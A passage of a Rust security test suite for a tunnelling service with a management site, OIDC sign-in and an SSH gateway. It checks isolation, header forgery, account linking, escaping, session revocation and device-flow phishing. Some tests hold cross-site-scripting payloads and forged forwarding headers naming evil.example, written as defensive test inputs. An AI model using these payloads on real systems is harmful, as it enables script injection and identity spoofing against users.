/// (`browser_a_names_previous_holder_gains_nothing_from_its_service_worker`), and doesn't keep
/// Carol out of Alice's private `app` either: by her second visit she reaches its content. The run
/// prints what Chrome did on each visit (the documents it loaded, the worker still registered).
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
#[ignore = "needs Chrome and Node 22+"]
async fn browser_a_relaying_worker_does_not_keep_the_visitor_out() {
    let run = isolation_in_a_browser(Worker::Relay).await;
    let (first, second) = (&run.r["app"], &run.r["app2"]);
    println!(
        "Relay: first visit ({}) {first} (documents {}), second visit ({}) {second} (documents {}), worker {}",
        run.r["appNavigate"],
        run.r["appDocuments"],
        run.r["app2Navigate"],
        run.r["app2Documents"],
        run.r["appWorker2"]
    );
    assert!(
        second["text"].as_str().is_some_and(|t| t.contains("alice-secret-content")),
        "the relaying worker kept Carol out of Alice's app: first visit {first}, second {second}"
    );
}

/// SEC-027 end to end, SEC-012, ISO-B5, ISO-R5, S8, P10. Carol signed in to the name's earlier
/// private tunnel (Alice's), then opened Mallory's public `app` once, whose worker (`Reader`) never
/// lets a navigation reach the server; then `app` is Alice's private tunnel again, a new tunnel.
/// The worker reads nothing of it as Carol: her cookie from the earlier tunnel must not count
/// there, so none of SEC-012's measures is skipped. The control: in phase "first" she reached the
/// earlier tunnel's content.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
#[ignore = "needs Chrome and Node 22+"]
async fn browser_a_cookie_from_the_names_earlier_tunnel_gives_a_worker_nothing() {
    let run = isolation_in_a_browser_with(Worker::Reader, true).await;
    let app = &run.r["app"];
    let text = app["text"].as_str().unwrap_or_default();
    assert!(
        !(text.contains("stolen:") && text.contains("alice-secret-content")),
        "ISO-B5 (Reader worker, SEC-027): with a cookie from the name's earlier tunnel, Mallory's worker read Alice's new private app as Carol: {app}, still registered: {}",
        run.r["appWorker"]
    );
}

/// ISO-I4 (the client's address), `forwarded.rs`. A client that isn't a trusted proxy can't say
/// who it is or how it came: the application gets `X-Forwarded-For` with the client's real address
/// only, `X-Forwarded-Host` and `X-Forwarded-Proto` as the server saw them, and no `Forwarded` or
/// `X-Real-IP`, on a pooled request and an upgrade. The control: what the client sends of its own
/// arrives.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_client_cannot_say_where_it_comes_from() {
    let env = Env::new(Tls::DevCa).await;
    let cast = Cast::new(&env).await;
    let app = EvilApp::start(with_upgrades("site")).await;
    let site = hostname(cast.add(&env, &cast.laptop_a, &[&app.port.to_string(), "--name", "site", "--public"]).await["public_url"].as_str().unwrap());
    let p = env.https_port;
    let forged = "X-Forwarded-For: 6.6.6.6\r\nX-Forwarded-For: 7.7.7.7, 8.8.8.8\r\nForwarded: for=6.6.6.6;proto=http;host=evil.example\r\nX-Real-IP: 6.6.6.6\r\n\
                  X-Forwarded-Host: evil.example\r\nX-Forwarded-Proto: http\r\nX-Theirs: 1\r\n";
    raw(&env, &site, p, format!("GET /pooled HTTP/1.1\r\nHost: {site}:{p}\r\n{forged}Connection: close\r\n\r\n").as_bytes()).await;
    let (_ws, head) = raw_head(&env, &site, p, upgrade_request(&site, p, "/ws", "", forged).as_bytes()).await;
    assert!(head.starts_with("HTTP/1.1 101"), "{head}");
    let mut wrong = Vec::new();
    for s in app.seen().into_iter().filter(|s| s.path != "/") {
        let got = |n: &str| s.all(n).join(" | ");
        let want = [("x-forwarded-for", "127.0.0.1".to_string()), ("forwarded", String::new()), ("x-real-ip", String::new()), ("x-forwarded-host", site.clone()), ("x-forwarded-proto", "https".into()), ("x-theirs", "1".into())];
        for (n, w) in want {
            if got(n) != w {
                wrong.push(format!("{}: {n} = {:?}, not {w:?}", s.path, got(n)));
            }
        }
    }
    assert_eq!(app.paths().iter().filter(|p| *p != "/").count(), 2, "{:?}", app.paths());
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

// ---- T03: identity, sessions and the management site -------------------------------------------

/// A GET over plain HTTP to the fake provider: the status and the redirect's target.
async fn plain_get(url: &str) -> (StatusCode, String) {
    use http_body_util::BodyExt;
    let uri: http::Uri = url.parse().unwrap();
    let stream = tokio::net::TcpStream::connect((uri.host().unwrap(), uri.port_u16().unwrap())).await.unwrap();
    let (mut sender, conn) = hyper::client::conn::http1::handshake(hyper_util::rt::TokioIo::new(stream)).await.unwrap();
    tokio::spawn(conn);
    let req = http::Request::builder()
        .uri(uri.path_and_query().unwrap().as_str())
        .header(http::header::HOST, uri.authority().unwrap().as_str())
        .body(http_body_util::Empty::<bytes::Bytes>::new())
        .unwrap();
    let resp = sender.send_request(req).await.unwrap();
    let status = resp.status();
    let location = resp.headers().get(http::header::LOCATION).map(|v| v.to_str().unwrap().to_string()).unwrap_or_default();
    resp.into_body().collect().await.unwrap();
    (status, location)
}

/// A browser signing in through provider `id`, which answers at once as whoever its
/// `FakeOidc::person` is: the callback's answer.
async fn oidc_sign_in(env: &Env, id: &str) -> common::UiResponse {
    let start = env.ui(&format!("/auth/oidc/{id}"), None, None).await;
    assert_eq!(start.status, StatusCode::SEE_OTHER, "{}", start.html);
    let attempt = start.cookie.clone().expect("attempt cookie");
    let (status, back) = plain_get(start.location.as_deref().unwrap()).await;
    assert_eq!(status, StatusCode::FOUND);
    let callback = back.strip_prefix(&format!("https://{}:{}", env.mgmt_host, env.mgmt_port)).expect("back to the management host").to_string();
    env.ui(&callback, Some(&attempt), None).await
}

/// An administrator adds an OpenID Connect provider on the Settings page, with `options` on.
async fn add_provider(env: &Env, admin_cookie: &str, idp: &common::FakeOidc, id: &str, options: &[&'static str]) {
    let form = env.ui("/settings/providers/new?type=oidc", Some(admin_cookie), None).await;
    let mut f: Vec<(&str, String)> = vec![
        ("csrf", form.csrf()),
        ("type", "oidc".into()),
        ("id", id.into()),
        ("url", idp.issuer.clone()),
        ("label", format!("IdP {id}")),
        ("client_id", common::OIDC_CLIENT.into()),
        ("client_secret", common::OIDC_SECRET.into()),
    ];
    f.extend(options.iter().map(|o| (*o, "on".to_string())));
    let pairs: Vec<(&str, &str)> = f.iter().map(|(k, v)| (*k, v.as_str())).collect();
    let r = env.ui("/settings/providers/new", Some(admin_cookie), Some(&pairs)).await;
    assert_eq!(r.location.as_deref(), Some("/settings?done=provider-added"), "{}", r.html);
}

/// The audit log, as the admin token reads it.
async fn audit(env: &Env, admin: &str) -> Vec<Value> {
    env.api("GET", "/api/v1/audit?limit=1000", Some(admin)).await.1["entries"].as_array().cloned().unwrap_or_default()
}

/// ISO-I8, S7, L14, LR-03. Root, an administrator, reaches none of Alice's private tunnels by his
/// role, but can make himself a way in: a provider he adds that says he is Alice (linking by
/// address), and a tag rule that gives `team:a` for a claim only his provider gives. Each works
/// end to end (that is the control: they are real ways in), and the audit log has every step with
/// what it names: Root adding the provider and the rule, Alice's account linked to his provider,
/// his own account linked, and the tag the rule gave him.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn an_administrators_own_provider_and_rules_are_ways_in_the_audit_log_shows() {
    let env = server().await;
    let cast = Cast::new(&env).await;
    let idp = common::FakeOidc::start().await;
    let app = CountingApp::start("alice-wiki").await;
    let wiki = hostname(cast.add(&env, &cast.laptop_a, &[&app.port.to_string(), "--name", "wiki", "--tag", TEAM_A]).await["public_url"].as_str().unwrap());
    assert!(tunnel_cookie(&env, &wiki, &cast.root.cookie).await.is_err(), "the control: Root reaches nothing by his role");

    add_provider(&env, &cast.root.cookie, &idp, "rootidp", &["link_by_email"]).await;
    // A provider that says he is Alice.
    *idp.person.lock().unwrap() = common::OidcPerson::new("root-as-alice", &cast.alice.email);
    let r = oidc_sign_in(&env, "rootidp").await;
    let as_alice = r.cookie.clone().unwrap_or_else(|| panic!("Root's provider signs in as Alice: {} {}", r.status, r.html));
    assert!(tunnel_cookie(&env, &wiki, &as_alice).await.is_ok(), "a way in: Alice's tunnel opens");
    // A rule for a claim only his provider gives.
    let rule = json!({ "source": idp.issuer, "claim": "groups", "value": "root-only", "tag": TEAM_A });
    let (s, v) = env.api_json("POST", "/api/v1/tag-rules", Some(&cast.root.api), rule).await;
    assert_eq!(s, StatusCode::CREATED, "{v}");
    let mut root = common::OidcPerson::new("root-sub", &cast.root.email);
    root.claims = json!({ "groups": ["root-only"] });
    *idp.person.lock().unwrap() = root;
    let r = oidc_sign_in(&env, "rootidp").await;
    let as_root = r.cookie.clone().unwrap_or_else(|| panic!("Root signs in through his provider: {} {}", r.status, r.html));
    assert!(tunnel_cookie(&env, &wiki, &as_root).await.is_ok(), "a way in: the rule's tag opens Alice's tunnel");

    let log = audit(&env, &cast.admin).await;
    let has = |action: &str, actor: Option<&str>, resource: Option<&str>, detail: &str| {
        log.iter().any(|e| e["action"] == action && actor.is_none_or(|a| e["actor"] == a) && resource.is_none_or(|r| e["resource"] == r) && e["detail"].as_str().unwrap_or_default().contains(detail))
    };
    let mut missing = Vec::new();
    for (what, found) in [
        ("Root adding the provider", has("settings.oidc.create", Some(&cast.root.id), Some("rootidp"), &idp.issuer)),
        ("Root adding the rule", has("tag_rule.create", Some(&cast.root.id), None, TEAM_A)),
        ("Alice's account linked to Root's provider", has("user.link", None, Some(&cast.alice.id), "oidc:rootidp")),
        ("Root's account linked to his provider", has("user.link", None, Some(&cast.root.id), "oidc:rootidp")),
        ("the tag the rule gave Root", has("user.rule_tags", None, Some(&cast.root.id), TEAM_A)),
    ] {
        if !found {
            missing.push(what);
        }
    }
    let shown: Vec<String> = log.iter().take(30).map(|e| format!("{} {} {} {}", e["actor"], e["action"], e["resource"], e["detail"])).collect();
    assert!(missing.is_empty(), "the audit log doesn't show {missing:?}:\n{}", shown.join("\n"));
}

/// LR-03, L14, ISO-I8. An address a provider didn't verify proves nothing: through a provider
/// that links by address it reaches no existing account and makes no new one, even in an allowed
/// domain; and through a provider an administrator told to trust its addresses, the new account
/// it makes doesn't count as having a confirmed address, so an email-domain tag rule gives it
/// nothing. The control: a verified address in the domain gets the rule's tag and opens Bob's
/// tunnel.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn an_address_no_provider_verified_reaches_no_account_and_no_tag() {
    let env = Env::with_settings(Tls::DevCa, "trusted_proxies = [\"127.0.0.1/32\"]", "[users]\nallowed_email_domains = [\"example.org\"]").await;
    let cast = Cast::new(&env).await;
    let (strict, trusting) = (common::FakeOidc::start().await, common::FakeOidc::start().await);
    let app = CountingApp::start("bob-ci").await;
    let ci = hostname(cast.add(&env, &cast.laptop_b, &[&app.port.to_string(), "--name", "ci", "--tag", TEAM_B]).await["public_url"].as_str().unwrap());
    add_provider(&env, &cast.root.cookie, &strict, "strict", &["link_by_email"]).await;
    add_provider(&env, &cast.root.cookie, &trusting, "trusting", &["link_by_email", "trust_email"]).await;
    let (s, v) = env.api_json("POST", "/api/v1/tag-rules", Some(&cast.admin), json!({ "source": "*", "claim": "", "value": "example.org", "tag": TEAM_B })).await;
    assert_eq!(s, StatusCode::CREATED, "{v}");
    let unverified = |sub: &str, email: &str| {
        let mut p = common::OidcPerson::new(sub, email);
        p.verified = false;
        p
    };
    let users = async || env.api("GET", "/api/v1/users", Some(&cast.admin)).await.1["users"].as_array().cloned().unwrap_or_default();
    let mut wrong = Vec::new();

    // Through the strict provider: Alice's address, and a new one in the allowed domain.
    for (sub, email) in [("s-1", cast.alice.email.as_str()), ("s-2", "eve@example.org")] {
        *strict.person.lock().unwrap() = unverified(sub, email);
        let r = oidc_sign_in(&env, "strict").await;
        if r.cookie.is_some() || r.status != StatusCode::FORBIDDEN {
            wrong.push(format!("strict, unverified {email}: {} signed in", r.status));
        }
    }
    if users().await.iter().any(|u| u["email"] == "eve@example.org") {
        wrong.push("strict: an unverified address made an account".into());
    }
    // Through the trusting provider: an account, as its administrator chose, but no confirmed address.
    *trusting.person.lock().unwrap() = unverified("t-1", "mal@example.org");
    let r = oidc_sign_in(&env, "trusting").await;
    let mal = r.cookie.clone().unwrap_or_else(|| panic!("the trusting provider makes an account: {} {}", r.status, r.html));
    // The control: a verified address in the domain.
    *strict.person.lock().unwrap() = common::OidcPerson::new("s-3", "dev@example.org");
    let r = oidc_sign_in(&env, "strict").await;
    let dev = r.cookie.clone().unwrap_or_else(|| panic!("the control: a verified address signs in: {} {}", r.status, r.html));
    // A sign-in that confirms an address doesn't reload the directory, so the email-domain rule
    // counts it only from the next change anyone makes (TESTS.md, "Leads settled", LR-03). One here.
    env.api_json("POST", "/api/v1/tags", Some(&cast.admin), json!({ "name": "unrelated" })).await;
    assert!(tunnel_cookie(&env, &ci, &dev).await.is_ok(), "the control: the email-domain rule gives team:b");
    if let Ok(c) = tunnel_cookie(&env, &ci, &mal).await {
        wrong.push(format!("trusting, unverified mal@example.org got team:b from the email-domain rule and opened ci ({c:.20}…)"));
    }
    if users().await.iter().any(|u| u["email"] == "mal@example.org" && u["email_verified"] == true) {
        wrong.push("trusting: an address it didn't vouch for counts as confirmed".into());
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// LR-07, ISO-B (the gate's own pages). `data/gate.rs` writes the visitor's address into its "no
/// access" page without escaping it, so no way of making an account may keep an address with
/// markup: an administrator through the API, a provider (a verified address, in an allowed domain),
/// and an invitation. The control: the page names a plain address, and plain addresses are kept.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn no_way_in_keeps_an_address_with_markup() {
    let smtp = common::FakeSmtp::start().await;
    let env = Env::with_settings(Tls::DevCa, "trusted_proxies = [\"127.0.0.1/32\"]", &format!("[users]\nallowed_email_domains = [\"example.org\"]\n{}", smtp.config())).await;
    let cast = Cast::new(&env).await;
    let idp = common::FakeOidc::start().await;
    add_provider(&env, &cast.root.cookie, &idp, "idp", &[]).await;
    let marked = [
        "<img src=x onerror=alert(1)>@example.org",
        "\"><script>alert(1)</script>@example.org",
        "a'onmouseover='alert(1)@example.org",
        "x@example.org<b>",
        "<b>x</b>@example.org",
    ];
    let mut wrong = Vec::new();
    for (i, email) in marked.iter().enumerate() {
        let (s, v) = env.api_json("POST", "/api/v1/users", Some(&cast.admin), json!({ "email": email, "password": format!("{PASSWORD} first") })).await;
        if s.is_success() {
            wrong.push(format!("the API kept {email:?}: {v}"));
        }
        let (s, v) = env.api_json("POST", "/api/v1/invitations", Some(&cast.admin), json!({ "email": email })).await;
        if s.is_success() {
            wrong.push(format!("an invitation kept {email:?}: {v}"));
        }
        *idp.person.lock().unwrap() = common::OidcPerson::new(&format!("m-{i}"), email);
        let r = oidc_sign_in(&env, "idp").await;
        if r.cookie.is_some() {
            wrong.push(format!("a provider's verified {email:?} signed in"));
        }
    }
    let (_, users) = env.api("GET", "/api/v1/users", Some(&cast.admin)).await;
    for u in users["users"].as_array().unwrap() {
        let e = u["email"].as_str().unwrap_or_default();
        if e.contains(['<', '>', '"', '\'']) {
            wrong.push(format!("kept {e:?}"));
        }
    }
    // The controls: a plain address from the provider is kept, and the page names it.
    *idp.person.lock().unwrap() = common::OidcPerson::new("plain", "plain@example.org");
    assert!(oidc_sign_in(&env, "idp").await.cookie.is_some(), "the control: a plain verified address in the domain signs in");
    let app = CountingApp::start("wiki").await;
    let wiki = hostname(cast.add(&env, &cast.laptop_a, &[&app.port.to_string(), "--name", "wiki", "--tag", TEAM_A]).await["public_url"].as_str().unwrap());
    let carol = tunnel_cookie(&env, &wiki, &cast.carol.cookie).await.unwrap();
    env.api_json("PATCH", &format!("/api/v1/users/{}", cast.carol.id), Some(&cast.admin), json!({ "tags": [TEAM_B] })).await;
    let page = env.tunnel_get(&wiki, "/", &carol, true).await;
    assert!(page.status == StatusCode::FORBIDDEN && page.body.contains("signed in as carol@example.com"), "the control: {} {}", page.status, page.body);
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// ISO-I6, ISO-I7 (management sessions), L13. Every way an account is taken back ends its
/// management sessions at once, and a session does only its own job: "sign out everywhere" from
/// another session, a password change, a password reset by an administrator, disabling the
/// account; and when Root stops being an administrator, his open session loses the administrator's
/// pages at once. A session's cookie is no API token. The control before each: the session works.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn taking_an_account_back_ends_its_management_sessions_at_once() {
    let env = server().await;
    let cast = Cast::new(&env).await;
    let works = async |cookie: &str| env.ui("/account", Some(cookie), None).await.status == StatusCode::OK;
    let mut wrong = Vec::new();

    // Sign out everywhere, from a second session.
    let id = member(&env, &cast.admin, "dan@example.com", &[], true).await;
    let (old, new) = (common::cast::sign_in_again(&env, "dan@example.com").await, common::cast::sign_in_again(&env, "dan@example.com").await);
    assert!(works(&old).await, "the control");
    let token = csrf(&env, &new).await;
    env.ui("/account/logout-everywhere", Some(&new), Some(&[("csrf", &token)])).await;
    if works(&old).await {
        wrong.push("sign out everywhere left another session working".to_string());
    }
    // A password change.
    let (old, new) = (common::cast::sign_in_again(&env, "dan@example.com").await, common::cast::sign_in_again(&env, "dan@example.com").await);
    assert!(works(&old).await, "the control");
    let form = env.ui("/password", Some(&new), None).await;
    let next = format!("{PASSWORD} two");
    let changed = env.ui("/password", Some(&new), Some(&[("csrf", &form.csrf()), ("current", PASSWORD), ("new", &next), ("repeat", &next)])).await;
    assert!(changed.cookie.is_some(), "the control: the password changed: {}", changed.html);
    if works(&old).await {
        wrong.push("a password change left another session working".to_string());
    }
    // A reset by an administrator.
    let s = changed.cookie.unwrap();
    assert!(works(&s).await, "the control");
    env.api("POST", &format!("/api/v1/users/{id}/password"), Some(&cast.admin)).await;
    if works(&s).await {
        wrong.push("a password reset left a session working".to_string());
    }
    // Disabling.
    let s = cast.mallory.cookie.clone();
    assert!(works(&s).await, "the control");
    assert!(env.api("POST", "/api/v1/tokens", Some(s.split_once('=').unwrap().1)).await.0 == StatusCode::UNAUTHORIZED, "a session's cookie is no API token");
    env.api_json("PATCH", &format!("/api/v1/users/{}", cast.mallory.id), Some(&cast.admin), json!({ "disabled": true })).await;
    if works(&s).await {
        wrong.push("disabling an account left its session working".to_string());
    }
    // A role taken away.
    assert_eq!(env.ui("/users", Some(&cast.root.cookie), None).await.status, StatusCode::OK, "the control: Root's session reaches an administrator's page");
    env.api_json("PATCH", &format!("/api/v1/users/{}", cast.root.id), Some(&cast.admin), json!({ "role": "member" })).await;
    let after = env.ui("/users", Some(&cast.root.cookie), None).await;
    if after.status == StatusCode::OK {
        wrong.push("Root's open session kept the administrator's pages after he stopped being one".to_string());
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// ISO-B2. What a GET to the management host does, from a sibling tunnel's page (a link, an image,
/// a form with `method=get`; the browser sends the session cookie, same-site): every GET route in
/// the matrix, as Carol, with `Sec-Fetch-Site: same-site`. None writes the audit log, sets a
/// cookie or ends her session, except the ones decided here: `/auth/tunnel`, which issues a code
/// only to the named tunnel's own callback (a sign-in Carol may make anyway), and `/auth/oidc/*`,
/// which only start or finish a sign-in in the browser that holds the attempt. The control: her
/// session works before and after.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_get_from_a_sibling_changes_nothing_on_the_management_host() {
    let env = server().await;
    let cast = Cast::new(&env).await;
    let app = CountingApp::start("alice-wiki").await;
    let wiki = cast.add(&env, &cast.laptop_a, &[&app.port.to_string(), "--name", "wiki", "--tag", TEAM_A]).await;
    let host = hostname(wiki["public_url"].as_str().unwrap());
    let tunnel = wiki["id"].as_str().unwrap().to_string();
    let fill = |s: &str| {
        s.replace("{tunnel}", &tunnel).replace("{name}", "wiki").replace("{agent}", &cast.laptop_a.id).replace("{user}", &cast.carol.id).replace("{host}", &host).replace("{nobody}", "zz-nobody-0")
    };
    let works = async || env.ui("/account", Some(&cast.carol.cookie), None).await.status == StatusCode::OK;
    assert!(works().await, "the control");
    let effects = ["/auth/tunnel", "/auth/oidc/{id}", "/auth/oidc/{id}/callback"];
    let mut wrong = Vec::new();
    let mut sent = 0;
    for row in ROUTES.iter().filter(|r| r.method == "GET" && matches!(r.side, Side::Ui | Side::Open | Side::Both)) {
        let before = audit(&env, &cast.admin).await.len();
        let path = fill(row.path);
        let cookie = cast.carol.cookie.clone();
        let headers = [("cookie", cookie.as_str()), ("sec-fetch-site", "same-site"), ("sec-fetch-mode", "navigate"), ("sec-fetch-dest", "document"), ("referer", "https://wiki.t.test/")];
        let (status, h, _) = mgmt_request(&env, "GET", &path, &headers, "").await;
        sent += 1;
        if effects.contains(&row.pattern) {
            continue;
        }
        let set: Vec<&str> = h.get_all(http::header::SET_COOKIE).iter().filter_map(|v| v.to_str().ok()).collect();
        let wrote = audit(&env, &cast.admin).await.len() - before;
        if !set.is_empty() || wrote > 0 {
            wrong.push(format!("GET {path} ({status}): sets {set:?}, writes {wrote} audit entries"));
        }
    }
    assert!(sent > 40, "only {sent} GETs");
    assert!(works().await, "Carol's session ended");
    assert_eq!(app.hits(), 0, "a GET reached Alice's app");
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// L16, ISO-Q4. The device flow can be phished: an attacker starts `magicpipes login` and sends
/// the victim the approval link. What the victim sees says where the request came from (its
/// address, which isn't hers), how long ago, and the machine's name as plain text, so a name like
/// "Your laptop" written in markup can't pass for the page's own words; the code has 8 symbols of
/// 32. Approving it is in the audit log under her name. The control: her own request shows her
/// address.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn the_approval_page_says_where_a_sign_in_came_from() {
    let env = server().await;
    let cast = Cast::new(&env).await;
    let start = |client: &'static str, name: &'static str| {
        let env = &env;
        async move {
            let (s, h, body) = mgmt_request(env, "POST", "/api/v1/device", &[("x-forwarded-for", client), ("content-type", "application/json")], &json!({ "agent_name": name }).to_string()).await;
            assert!(s.is_success(), "{s} {h:?} {body}");
            serde_json::from_str::<Value>(&body).unwrap()
        }
    };
    let name = "<b>Your laptop</b><script>alert(1)</script>";
    let v = start("203.0.113.66", name).await;
    let code = v["user_code"].as_str().unwrap_or_else(|| panic!("{v}")).to_string();
    let symbols: String = code.chars().filter(|c| *c != '-').collect();
    assert!(symbols.len() == 8 && symbols.chars().all(|c| "ABCDEFGHJKLMNPQRSTUVWXYZ23456789".contains(c)), "{code}");
    let page = env.ui(&format!("/cli?code={code}"), Some(&cast.carol.cookie), None).await;
    let mut wrong = Vec::new();
    if !page.html.contains("203.0.113.66") {
        wrong.push("the page doesn't say where the request came from".to_string());
    }
    if page.html.contains("<b>Your laptop</b>") || page.html.contains("<script>alert(1)") {
        wrong.push("the machine's name is written as markup".to_string());
    }
    let mine = start("198.51.100.7", "carols-laptop").await;
    let own = env.ui(&format!("/cli?code={}", mine["user_code"].as_str().unwrap()), Some(&cast.carol.cookie), None).await;
    assert!(own.html.contains("198.51.100.7") && own.html.contains("carols-laptop"), "the control: {}", own.html);
    let approve = env.ui("/cli", Some(&cast.carol.cookie), Some(&[("csrf", &own.csrf()), ("code", mine["user_code"].as_str().unwrap()), ("answer", "approve")])).await;
    assert!(approve.status.is_redirection() || approve.status.is_success(), "{} {}", approve.status, approve.html);
    if !audit(&env, &cast.admin).await.iter().any(|e| e["actor"] == cast.carol.id.as_str() && e["action"] == "device.approve") {
        wrong.push("approving isn't in the audit log under Carol's name".to_string());
    }
    assert!(wrong.is_empty(), "{}\n{}", wrong.join("\n"), page.html);
}

/// L04, ISO-C6. Alert email reaches only people who may see what it's about: an alert on Alice's
/// tunnel goes to Alice, who asked for hers, and to an administrator who asked for all; not to
/// Mallory, who asked for hers (a member can't ask for all), nor to Carol, who may use the tunnel
/// but doesn't manage it. The controls: Alice and the administrator get it.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn alert_email_reaches_only_those_who_may_see_its_subject() {
    let smtp = common::FakeSmtp::start().await;
    let env = Env::with_settings(Tls::DevCa, "trusted_proxies = [\"127.0.0.1/32\"]", &smtp.config()).await;
    let cast = Cast::new(&env).await;
    let app = CountingApp::start("alice-wiki").await;
    let wiki = cast.add(&env, &cast.laptop_a, &[&app.port.to_string(), "--name", "wiki", "--tag", TEAM_A]).await;
    let id = wiki["id"].as_str().unwrap().to_string();
    // Each confirms their address and asks for alert email.
    for (p, choice) in [(&cast.alice, "mine"), (&cast.root, "all"), (&cast.mallory, "mine"), (&cast.carol, "mine")] {
        let account = env.ui("/account", Some(&p.cookie), None).await;
        let sent = env.ui("/account/address", Some(&p.cookie), Some(&[("csrf", &account.csrf())])).await;
        assert!(sent.status.is_redirection(), "{}: {} {}", p.email, sent.status, sent.html);
        let code = smtp.wait_for(&p.email, 1).await.code();
        let confirmed = env.ui("/account/address/confirm", Some(&p.cookie), Some(&[("csrf", &account.csrf()), ("code", &code)])).await;
        assert!(confirmed.location.as_deref().is_some_and(|l| l.contains("done=")), "{}: {} {}", p.email, confirmed.status, confirmed.html);
        let saved = env.ui("/account/alerts", Some(&p.cookie), Some(&[("csrf", &account.csrf()), ("alert_email", choice)])).await;
        assert_eq!(saved.location.as_deref(), Some("/account?done=alert-email-on"), "{}: {}", p.email, saved.html);
    }
    let before = |p: &common::cast::Person| smtp.sent_to(&p.email).len();
    let counts: Vec<usize> = [&cast.alice, &cast.root, &cast.mallory, &cast.carol].iter().map(|p| before(p)).collect();
    // Two failed reports from outside open an alert on Alice's tunnel.
    let report = json!({ "results": [{ "tunnel": id, "ok": false, "said": "couldn't look up wiki" }] });
    for _ in 0..2 {
        let (s, v) = env.api_json("POST", "/api/v1/probes", Some(&cast.alice.api), report.clone()).await;
        assert_eq!((s, v["kept"].as_u64()), (StatusCode::OK, Some(1)), "{v}");
    }
    env.eventually("Alice's alert email", Duration::from_secs(90), || async { smtp.sent_to(&cast.alice.email).len() > counts[0] }).await;
    env.eventually("Root's alert email", Duration::from_secs(30), || async { smtp.sent_to(&cast.root.email).len() > counts[1] }).await;
    let mut wrong = Vec::new();
    for (p, n) in [(&cast.mallory, counts[2]), (&cast.carol, counts[3])] {
        let got: Vec<String> = smtp.sent_to(&p.email).into_iter().skip(n).map(|m| m.text).collect();
        if !got.is_empty() {
            wrong.push(format!("{} got {:?}", p.email, got));
        }
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

// ---- T04: ports, SSH, terminals and desktops (W4) ------------------------------------------------

/// The W4 world: the cast on a server with an SSH gateway, Alice's tunnels of every kind
/// ([`EveryKind`], on laptop-a), and a real sshd behind `box` that trusts the server's certificates
/// and lets carol@example.com log in as the account running the tests. Carol's own key is on her
/// account for the gateway. `top` goes before the first section (the default trusts
/// `X-Forwarded-For` from loopback, as [`server`] does), `ports` at the end of `[ports]`, `ssh` at
/// the end of `[ssh]`, `sshd` at the end of sshd's configuration. `None` where this machine has no
/// OpenSSH server and client (CI must have them).
struct W4 {
    env: Env,
    cast: Cast,
    every: EveryKind,
    sshd: common::Sshd,
    gateway: u16,
    /// The account on this machine sshd lets people log in as.
    me: String,
    carol_ssh: common::SshClient,
    /// The server's SSH user CA, as sshd trusts it.
    ca: String,
    _apps: (common::App, common::App, CountingApp),
}

async fn w4(top: Option<&str>, ports: &str, ssh: &str, sshd: &str) -> Option<W4> {
    let gateway = common::free_port();
    let top = top.unwrap_or("trusted_proxies = [\"127.0.0.1/32\"]");
    let env = Env::with_settings(Tls::DevCa, top, &format!("{ports}\n[ssh]\nlisten = \"127.0.0.1:{gateway}\"\n{ssh}")).await;
    let admin = env.admin_token();
    let (_, ca) = env.api("GET", "/api/v1/ssh-ca", Some(&admin)).await;
    let ca = ca["public_key"].as_str().expect("the gateway's certificate authority").to_string();
    let me = common::Sshd::login();
    let principals = env.root.join("principals");
    std::fs::create_dir_all(&principals).unwrap();
    std::fs::write(env.root.join("ca.pub"), format!("{ca}\n")).unwrap();
    std::fs::write(principals.join(&me), "carol@example.com\n").unwrap();
    let extra = format!("TrustedUserCAKeys {}\nAuthorizedPrincipalsFile {}/%u\n{sshd}", env.root.join("ca.pub").display(), principals.display());
    let Some(sshd) = common::Sshd::start(&env.root, &extra).await else {
        assert!(std::env::var_os("CI").is_none(), "CI needs OpenSSH's server and client for this test");
        eprintln!("no OpenSSH here: skipping");
        return None;
    };
    let cast = Cast::new(&env).await;
    let carol_ssh = sshd.person("carol", gateway, true).await;
    let (s, v) = env.api_json("POST", "/api/v1/ssh-keys", Some(&cast.carol.api), json!({ "name": "carol", "public_key": carol_ssh.public })).await;
    assert_eq!(s, StatusCode::CREATED, "{v}");
    let (echo, vnc, web) = (common::tcp_echo_app().await, entry::vnc_app().await, CountingApp::start("alice-web").await);
    let targets = [("web", web.port), ("db", echo.port), ("dns", echo.port), ("box", sshd.port), ("pc", echo.port), ("pi", vnc.port), ("pub", echo.port)].into_iter().collect();
    let every = EveryKind::start(&env, &cast, targets).await;
    Some(W4 { env, cast, every, sshd, gateway, me, carol_ssh, ca, _apps: (echo, vnc, web) })
}

/// A connection to `port` on loopback that starts as a load balancer's does: a PROXY v1 header
/// naming `client` (v4 or v6).
async fn via_proxy(port: u16, client: &str) -> tokio::net::TcpStream {
    use tokio::io::AsyncWriteExt;
    let mut s = tokio::net::TcpStream::connect(("127.0.0.1", port)).await.unwrap();
    let family = if client.contains(':') { "TCP6" } else { "TCP4" };
    let to = if client.contains(':') { "::1" } else { "127.0.0.1" };
    let _ = s.write_all(format!("PROXY {family} {client} {to} 40000 {port}\r\n").as_bytes()).await;
    s
}

/// Whether the SSH gateway greets a connection: it does once the connection holds a place to
/// authenticate in.
async fn greets(s: &mut tokio::net::TcpStream) -> bool {
    use tokio::io::AsyncReadExt;
    let mut buf = [0u8; 8];
    matches!(tokio::time::timeout(Duration::from_secs(5), s.read_exact(&mut buf)).await, Ok(Ok(_)) if buf.starts_with(b"SSH-2.0"))
}

/// `ssh box '<command>'` through the gateway, held open: the process, once it printed `up`.
async fn ssh_held(who: &common::SshClient, name: &str) -> Result<tokio::process::Child, String> {
    use tokio::io::AsyncBufReadExt;
